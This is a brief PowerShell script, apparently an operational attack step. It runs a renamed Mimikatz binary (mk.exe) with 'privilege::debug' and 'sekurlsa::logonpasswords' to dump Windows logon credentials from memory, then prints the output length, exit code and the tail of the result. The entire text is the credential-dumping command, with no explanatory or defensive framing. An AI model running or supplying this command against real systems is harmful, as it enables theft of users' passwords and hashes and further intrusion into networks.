$ErrorActionPreference='Continue'
$o = & C:\Temp\mk.exe "privilege::debug" "sekurlsa::logonpasswords" "exit" 2>&1 | Out-String
"LEN=" + $o.Length + " RC=" + $LASTEXITCODE
"=== TAIL"; ($o -split "`n" | Select -Last 70) -join "`n"
